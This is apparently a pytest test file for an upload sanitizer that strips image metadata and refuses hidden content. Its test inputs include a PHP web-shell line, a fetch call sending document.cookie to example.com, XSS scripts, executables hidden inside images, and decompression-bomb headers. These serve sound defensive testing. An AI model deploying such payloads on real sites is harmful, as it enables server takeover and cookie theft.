"""The upload pipeline's content checks (app/services/file_checks.py; user rules 2026-12-10): only the bytes
decide, hidden content is refused, and what is kept is pixels only."""

import io
import random
import struct
import zlib
from collections.abc import Callable

import pytest
from PIL import Image, ImageCms, PngImagePlugin

from app.core.messages import ErrorCode
from app.services import file_checks
from app.services.file_checks import FileRefused, clean_image
from tests.fakes import EICAR

pytestmark = pytest.mark.unit

GPS_IFD = 0x8825
EXIF_IFD = 0x8769
XP_COMMENT, MAKER_NOTE = 0x9C9C, 0x927C
MAKE, MODEL, SOFTWARE, ORIENTATION, USER_COMMENT, IMAGE_DESCRIPTION = (
    0x010F,
    0x0110,
    0x0131,
    0x0112,
    0x9286,
    0x010E,
)
XMP = (
    b'<?xpacket begin="\xef\xbb\xbf" id="W5M0MpCehiHzreSzNTczkc9d"?>'
    b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
    b'<rdf:Description xmlns:xmp="http://ns.adobe.com/xap/1.0/" xmp:CreatorTool="Camera"/></rdf:RDF>'
    b'</x:xmpmeta><?xpacket end="w"?>'
)


def noise(size: tuple[int, int], seed: int) -> Image.Image:
    """Random pixels: like a real photo, the compressed data is close to random bytes."""
    rng = random.Random(seed)  # noqa: S311  # test pixels, not secrets
    return Image.frombytes("RGB", size, rng.randbytes(size[0] * size[1] * 3))


def encode(image: Image.Image, kind: str = "JPEG", **save: object) -> bytes:
    out = io.BytesIO()
    image.save(out, kind, **save)
    return out.getvalue()


def camera_exif(make: str, model: str, seed: int) -> bytes:
    exif = Image.Exif()
    exif[MAKE], exif[MODEL], exif[SOFTWARE] = make, model, "1.0.42"
    exif[ORIENTATION] = 1 + seed % 8
    exif[EXIF_IFD] = {0x9003: "2026:12:03 08:15:00", 0x829A: 1 / 120, 0x8827: 100 * (seed + 1)}
    exif[GPS_IFD] = {1: "N", 2: (19.0, 4.0, float(seed)), 3: "E", 4: (72.0, 52.0, 30.0)}
    return exif.tobytes()


def refused(data: bytes) -> ErrorCode:
    with pytest.raises(FileRefused) as caught:
        clean_image(data, 2048, 400, 85)
    return caught.value.reason


def png_chunk(chunk_type: bytes, body: bytes) -> bytes:
    crc = zlib.crc32(chunk_type + body) & 0xFFFFFFFF
    return struct.pack(">I", len(body)) + chunk_type + body + struct.pack(">I", crc)


def with_png_chunk(png: bytes, chunk: bytes) -> bytes:
    """`chunk` placed just before IEND (the last 12 bytes)."""
    return png[:-12] + chunk + png[-12:]


def jpeg_with_comment(comment: bytes) -> bytes:
    jpeg = encode(noise((64, 48), 1))
    segment = b"\xff\xfe" + struct.pack(">H", len(comment) + 2) + comment
    return jpeg[:2] + segment + jpeg[2:]


CAMERAS = [("Google", "Pixel 9"), ("samsung", "SM-S928B"), ("Apple", "iPhone 16"), ("OnePlus", "CPH2581")]
SRGB = ImageCms.ImageCmsProfile(ImageCms.createProfile("sRGB")).tobytes()


def real_photos() -> list[tuple[str, bytes]]:
    """24 photo-like files: noise pixels, every size class, the three formats, camera EXIF with GPS, an ICC
    profile, XMP, progressive and optimised JPEGs, PNG text chunks."""
    photos = []
    sizes = [
        (4032, 3024),
        (3024, 4032),
        (1920, 1080),
        (1080, 1920),
        (800, 600),
        (640, 640),
        (320, 240),
        (97, 31),
    ]
    for seed in range(24):
        size = sizes[seed % len(sizes)]
        if seed % 8 < 2:  # the big ones at a smaller scale, to keep the suite quick
            size = (size[0] // 3, size[1] // 3)
        image = noise(size, seed)
        make, model = CAMERAS[seed % len(CAMERAS)]
        kind = ("JPEG", "JPEG", "PNG", "WEBP")[seed % 4]
        if kind == "JPEG":
            extra = {"progressive": seed % 3 == 0, "optimize": seed % 2 == 0, "xmp": XMP} if seed % 5 else {}
            data = encode(
                image,
                "JPEG",
                quality=70 + seed,
                exif=camera_exif(make, model, seed),
                icc_profile=SRGB,
                **extra,
            )
        elif kind == "PNG":
            text = PngImagePlugin.PngInfo()
            text.add_text("Software", f"{make} {model}")
            text.add_text("Description", "Progress photo, week 12", zip=True)
            text.add_itxt("Comment", "प्रगति", lang="hi")
            data = encode(image, "PNG", pnginfo=text, icc_profile=SRGB)
        else:
            data = encode(image, "WEBP", quality=80, exif=camera_exif(make, model, seed), icc_profile=SRGB)
        photos.append((f"{seed:02}-{kind}-{size[0]}x{size[1]}-{make}", data))
    return photos


PHOTOS = real_photos()


@pytest.mark.parametrize("data", [data for _, data in PHOTOS], ids=[name for name, _ in PHOTOS])
def test_real_photos_pass_with_nothing_but_pixels_kept(data: bytes) -> None:
    clean = clean_image(data, 2048, 400, 85)

    for kept_bytes in (clean.data, clean.thumb):
        assert kept_bytes is not None
        kept = Image.open(io.BytesIO(kept_bytes))
        assert kept.format == "WEBP"
        assert not kept.getexif()
        assert {"exif", "xmp", "icc_profile"}.isdisjoint(kept.info)
        assert b"Google" not in kept_bytes
    assert max(clean.width, clean.height) <= 2048


def test_exif_and_gps_are_gone() -> None:
    original = encode(noise((300, 200), 7), exif=camera_exif("Google", "Pixel 9", 7))
    assert Image.open(io.BytesIO(original)).getexif().get_ifd(GPS_IFD)

    clean = clean_image(original, 2048, 400, 85)

    assert not Image.open(io.BytesIO(clean.data)).getexif()
    assert b"Pixel 9" not in clean.data


def test_a_png_is_accepted_whatever_it_was_declared_as() -> None:
    # No declared type reaches the checks at all: only the bytes are read.
    assert clean_image(encode(noise((40, 30), 2), "PNG"), 2048, 400, 85).width == 40


@pytest.mark.parametrize(
    "payload",
    [
        b"<!DOCTYPE html><html><body><script>alert(1)</script></body></html>",
        b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
        b"<?php system($_GET['c']); ?>",
        b"fetch('https://example.com/?c=' + document.cookie);",
        b"%PDF-1.4\n1 0 obj << >> endobj\n",
        b"PK\x03\x04" + bytes(40),
        b"\x7fELF\x02\x01\x01" + bytes(57),
        encode(noise((8, 8), 3), "GIF"),
        encode(noise((8, 8), 3), "BMP"),
    ],
    ids=["html", "svg", "php", "js", "pdf", "zip", "elf", "gif", "bmp"],
)
def test_anything_but_jpeg_png_or_webp_is_refused(payload: bytes) -> None:
    assert refused(payload) == ErrorCode.FILE_TYPE_NOT_ALLOWED


@pytest.mark.parametrize(
    "appended",
    [
        b"PK\x03\x04hidden.zip" + bytes(64),
        b"<script>alert(1)</script>",
        b"\x7fELF\x02\x01\x01" + bytes(9),
        b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0",
        b"\xff\xd9 more after a fake end",
    ],
    ids=["zip", "script", "elf", "exe", "fake-eoi"],
)
@pytest.mark.parametrize("kind", ["JPEG", "PNG", "WEBP"])
def test_anything_after_the_image_end_is_refused(kind: str, appended: bytes) -> None:
    assert refused(encode(noise((32, 32), 4), kind) + appended) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_a_little_padding_is_fine() -> None:
    assert clean_image(encode(noise((32, 32), 5)) + bytes(8), 2048, 400, 85).width == 32


def test_a_script_in_a_jpeg_comment_is_refused() -> None:
    assert (
        refused(jpeg_with_comment(b"nice photo <SCRIPT>alert(1)</script>"))
        == ErrorCode.FILE_HAS_HIDDEN_CONTENT
    )


def test_php_in_an_exif_field_is_refused() -> None:
    exif = Image.Exif()
    exif[IMAGE_DESCRIPTION] = "<?php system($_GET['c']); ?>"

    assert refused(encode(noise((32, 32), 6), exif=exif.tobytes())) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_a_script_in_an_exif_user_comment_is_refused() -> None:
    exif = Image.Exif()
    exif[EXIF_IFD] = {USER_COMMENT: b"ASCII\0\0\0javascript:alert(1)"}

    assert refused(encode(noise((32, 32), 6), exif=exif.tobytes())) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


@pytest.mark.parametrize("chunk_type", [b"tEXt", b"zTXt"])
def test_eicar_in_a_png_text_chunk_is_refused(chunk_type: bytes) -> None:
    text = EICAR if chunk_type == b"tEXt" else b"\0" + zlib.compress(EICAR)
    png = with_png_chunk(encode(noise((32, 32), 8), "PNG"), png_chunk(chunk_type, b"Comment\0" + text))

    assert refused(png) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_an_executable_in_xmp_is_refused() -> None:
    xmp = XMP.replace(b"Camera", b"MZ" + bytes(58) + struct.pack("<I", 64) + b"PE\0\0")

    assert refused(encode(noise((32, 32), 9), xmp=xmp)) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_a_decompression_bomb_is_refused() -> None:
    """A tiny PNG whose header claims 8000 x 8000 (64 MP): refused before any pixel is decoded."""
    small = encode(Image.new("RGB", (8, 8)), "PNG")
    header = struct.pack(">II", 8000, 8000) + small[24:29]  # width, height, then depth, colour, ...
    bomb = small[:8] + png_chunk(b"IHDR", header) + small[33:]

    assert refused(bomb) == ErrorCode.FILE_TOO_LARGE


@pytest.mark.parametrize("kind", ["PNG", "WEBP"])
def test_a_big_png_or_webp_is_refused_as_it_is_decoded_whole(kind: str) -> None:
    """A 40 MP WebP of 68 KB takes 600 MB to decode, more than the smallest server has."""
    assert refused(encode(Image.new("RGB", (4001, 3000)), kind)) == ErrorCode.FILE_TOO_LARGE


@pytest.mark.parametrize("kind", ["JPEG", "PNG", "WEBP"])
def test_a_truncated_image_is_refused(kind: str) -> None:
    whole = encode(noise((200, 150), 10), kind)

    assert refused(whole[: len(whole) // 2]) == ErrorCode.FILE_UNREADABLE


def test_an_animated_image_is_refused() -> None:
    frames = [noise((32, 32), seed) for seed in (11, 12)]
    animated = encode(frames[0], "WEBP", save_all=True, append_images=frames[1:])

    assert refused(animated) == ErrorCode.FILE_TYPE_NOT_ALLOWED


def test_a_script_in_an_unknown_png_chunk_is_refused() -> None:
    png = with_png_chunk(encode(noise((32, 32), 13), "PNG"), png_chunk(b"prVt", b"<?php echo 1; ?>"))

    assert refused(png) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_a_script_in_an_extra_webp_chunk_is_refused() -> None:
    webp = encode(noise((32, 32), 14), "WEBP")
    extra = b"JUNK" + struct.pack("<I", 8) + b"<%= x %>"
    riff = webp[:4] + struct.pack("<I", len(webp) - 8 + len(extra)) + webp[8:] + extra

    assert refused(riff) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_asp_in_a_jpeg_comment_is_refused() -> None:
    assert refused(jpeg_with_comment(b"<% Response.Write(1) %>")) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


@pytest.mark.parametrize("tag", [XP_COMMENT, USER_COMMENT])
def test_utf16_exif_text_is_read_before_searching(tag: int) -> None:
    text = "<script>alert(1)</script>".encode("utf-16-le")
    value = text if tag == XP_COMMENT else b"UNICODE\0" + text
    exif = Image.Exif()
    exif[EXIF_IFD if tag == USER_COMMENT else XP_COMMENT] = {tag: value} if tag == USER_COMMENT else value

    assert refused(encode(noise((32, 32), 15), exif=exif.tobytes())) == ErrorCode.FILE_HAS_HIDDEN_CONTENT


def test_binary_exif_tags_are_not_searched() -> None:
    """A camera's MakerNote is binary: a marker-like run of bytes in it is chance, not text."""
    exif = Image.Exif()
    exif[EXIF_IFD] = {MAKER_NOTE: b"\x01\x02#!/<?=\x00" + bytes(range(256))}

    assert clean_image(encode(noise((32, 32), 16), exif=exif.tobytes()), 2048, 400, 85).width == 32


def test_a_transparent_png_is_laid_on_white() -> None:
    clear = encode(Image.new("RGBA", (16, 16), (0, 0, 0, 0)), "PNG")

    kept = Image.open(io.BytesIO(clean_image(clear, 512, None, 85).data))

    assert kept.convert("RGB").getpixel((8, 8)) == (255, 255, 255)


def test_a_big_jpeg_is_decoded_small() -> None:
    """libjpeg's draft mode: the stored size is the asked one, from a reduced decode."""
    big = encode(noise((4000, 3000), 17), quality=50)

    clean = clean_image(big, 1024, 200, 85)

    assert (clean.width, clean.height) == (1024, 768)


@pytest.mark.parametrize("mode", ["RGB", "CMYK"])
def test_a_big_progressive_jpeg_is_refused_as_libjpeg_holds_it_whole(mode: str) -> None:
    def progressive(size: tuple[int, int]) -> bytes:
        return encode(Image.new(mode, size), progressive=True)

    assert refused(progressive((4001, 3000))) == ErrorCode.FILE_TOO_LARGE
    assert clean_image(progressive((4000, 3000)), 1024, None, 85).width == 1024


def test_a_long_narrow_jpeg_is_decoded_small_too() -> None:
    clean = clean_image(encode(Image.new("RGB", (30_000, 500))), 2048, None, 85)

    assert (clean.width, clean.height) == (2048, 34)


def test_a_jpeg_with_very_many_scans_is_refused_without_decoding_it() -> None:
    jpeg = encode(Image.new("RGB", (800, 600)), progressive=True)
    last_scan = jpeg[jpeg.rindex(b"\xff\xda") : -2]

    def with_scans(more: int) -> bytes:
        return jpeg[:-2] + last_scan * more + jpeg[-2:]

    assert refused(with_scans(5000)) == ErrorCode.FILE_UNREADABLE


async def test_whatever_the_libraries_stumble_over_is_unreadable(monkeypatch: pytest.MonkeyPatch) -> None:
    def stumbles(*args: object, **kwargs: object) -> None:
        raise TypeError("odd EXIF")

    monkeypatch.setattr("PIL.ImageOps.exif_transpose", stumbles)

    with pytest.raises(FileRefused) as caught:
        await file_checks.checked_image(encode(noise((64, 64), 3)), 2048, None, 85)
    assert caught.value.reason == ErrorCode.FILE_UNREADABLE


def frame_marked_progressive(jpeg: bytes) -> bytes:
    at = jpeg.index(b"\xff\xc0")
    return jpeg[:at] + b"\xff\xc2" + jpeg[at + 2 :]


def scan_of_one_channel(jpeg: bytes) -> bytes:
    at = jpeg.index(b"\xff\xda") + 4
    return jpeg[:at] + b"\x01" + jpeg[at + 1 :]


@pytest.mark.parametrize("crafted", [frame_marked_progressive, scan_of_one_channel])
def test_a_jpeg_with_one_scan_that_libjpeg_holds_whole_gets_the_lower_limit(
    crafted: Callable[[bytes], bytes],
) -> None:
    assert refused(crafted(encode(Image.new("RGB", (4001, 3000))))) == ErrorCode.FILE_TOO_LARGE
